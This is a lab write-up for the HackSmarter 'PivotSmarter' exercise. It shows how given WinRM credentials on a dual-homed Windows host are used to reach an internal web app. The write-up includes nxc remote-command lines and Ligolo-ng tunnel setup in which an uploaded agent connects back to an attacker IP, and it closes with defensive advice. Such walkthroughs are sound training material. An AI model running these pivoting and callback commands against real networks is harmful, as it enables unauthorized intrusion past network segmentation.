# PivotSmarter (Easy)

**HackSmarter lab:** https://www.hacksmarter.org/courses/f55c9746-5ea7-4da6-bfcf-6ac6e21b2921/take

> **Theme:** network pivoting. You are handed valid credentials; the "vulnerability" is reachability. A web server sits on an internal subnet you cannot route to, behind a Windows host you can.
> **Flags are per-deployment and read live - not published here.**

## Objective

Two hosts:

| Host | Role | You can reach it? | Creds given |
|------|------|-------------------|-------------|
| Windows Server (`ws.lab`) | bridge / pivot, WinRM | yes (via VPN) | `j.smith : <pivot-pw>` |
| Web Server (`web.lab`) | target, HTTP login | **no** - separate internal subnet | `t.ramsbey : <web-pw>` |

Log into the web app and read its flag. The catch is getting a packet to it at all.

## Confirm the segmentation

Over the VPN I can reach the Windows host but not the web host:

```
$ nc -zv $PIVOT 5985   # -> open  (WinRM)
$ nc -zv $WEB 80       # -> no route / timeout
```

So the web server lives on a subnet only the Windows host bridges. The creds are useless until I can route there.

## Foothold on the bridge

The given WinRM creds are local admin on the pivot:

```
$ nxc winrm $PIVOT -u j.smith -p '<pivot-pw>'
WINRM  $PIVOT  5985  EC2AMAZ-...  (Pwn3d!)   # local admin
```

## Reaching the segmented web app

There are two ways across, and the lab is named for the second one.

**Method A - exec-on-bridge relay (what I used; lightest).** I already have command
execution on the host that bridges the two subnets, so I don't need a tunnel just to read one
page: run the HTTP client *on the pivot*. First the login form:

```
$ nxc winrm $PIVOT -u j.smith -p '<pivot-pw>' \
    -x '(Invoke-WebRequest -UseBasicParsing http://$WEB/login.html).Content'
...<form action="auth.php" method="post"> username ... password ...
```

Then authenticate and read the response, still from the pivot:

```
$ nxc winrm $PIVOT -u j.smith -p '<pivot-pw>' -x \
  '(Invoke-WebRequest -UseBasicParsing -Uri http://$WEB/auth.php -Method POST \
     -Body @{username="t.ramsbey";password="<web-pw>"}).Content'
...<h1>Congratulations!</h1> ... The flag is: <code>[REDACTED - rotates per deployment]</code>
```

Zero binaries uploaded, no agent for EDR to catch - minimum footprint.

**Method B - Ligolo-ng TUN pivot (the taught technique; general-purpose).** When you need
your own tools (nmap, a browser, interactive shells) against the whole internal subnet, stand
up a tunnel. On the attacker:

```
sudo ip tuntap add user $USER mode tun ligolo && sudo ip link set ligolo up
sudo ip route add <internal_subnet>/24 dev ligolo
./proxy -selfcert                       # listens on :11601
```

Upload and run the agent on the pivot (via the WinRM session), pointing it back at the
attacker's VPN IP:

```
.\agent.exe -connect <attacker_vpn_ip>:11601 -ignore-cert
# in the ligolo console:  session -> select agent -> start
```

Now `$WEB` is routable from the attacker box directly - `nmap -p80 $WEB`, `curl`, a browser,
all work with no proxychains wrapper (that's Ligolo's main advantage over a SOCKS pivot).

## Result

Authenticated to the internal web app through the pivot and read its flag off the post-login
page. (Value rotates per deployment; the deliverable here is the pivot path, not the token.)

## Why it works / root cause

Network segmentation put the web server out of the attacker's direct reach, but the Windows
host was dual-homed - connected to *both* the attacker-facing subnet and the internal one.
Once you own a dual-homed host, segmentation is only a routing problem: either borrow the
host's network view (relay a request through it, Method A) or bridge your own stack onto the
internal subnet (TUN tunnel, Method B).

## Defence

- **Don't dual-home a jump host without strict egress control.** The bridge host should not be
  able to freely initiate connections from the attacker-facing subnet into the protected one;
  restrict which internal services it may reach, and to which ports.
- **Segment with host-based firewalls, not just subnets** - the web server should accept HTTP
  only from the specific front-ends that need it, not from any host on the bridge's subnet.
- **Watch the bridge for tunneling signals:** an outbound long-lived TCP connection to an
  external listener, a new `tun`/`tap` interface, or a signed-binary spawning a raw agent.
- **Rotate and scope credentials** - handing one account reach into a protected tier means its
  compromise collapses the segmentation.
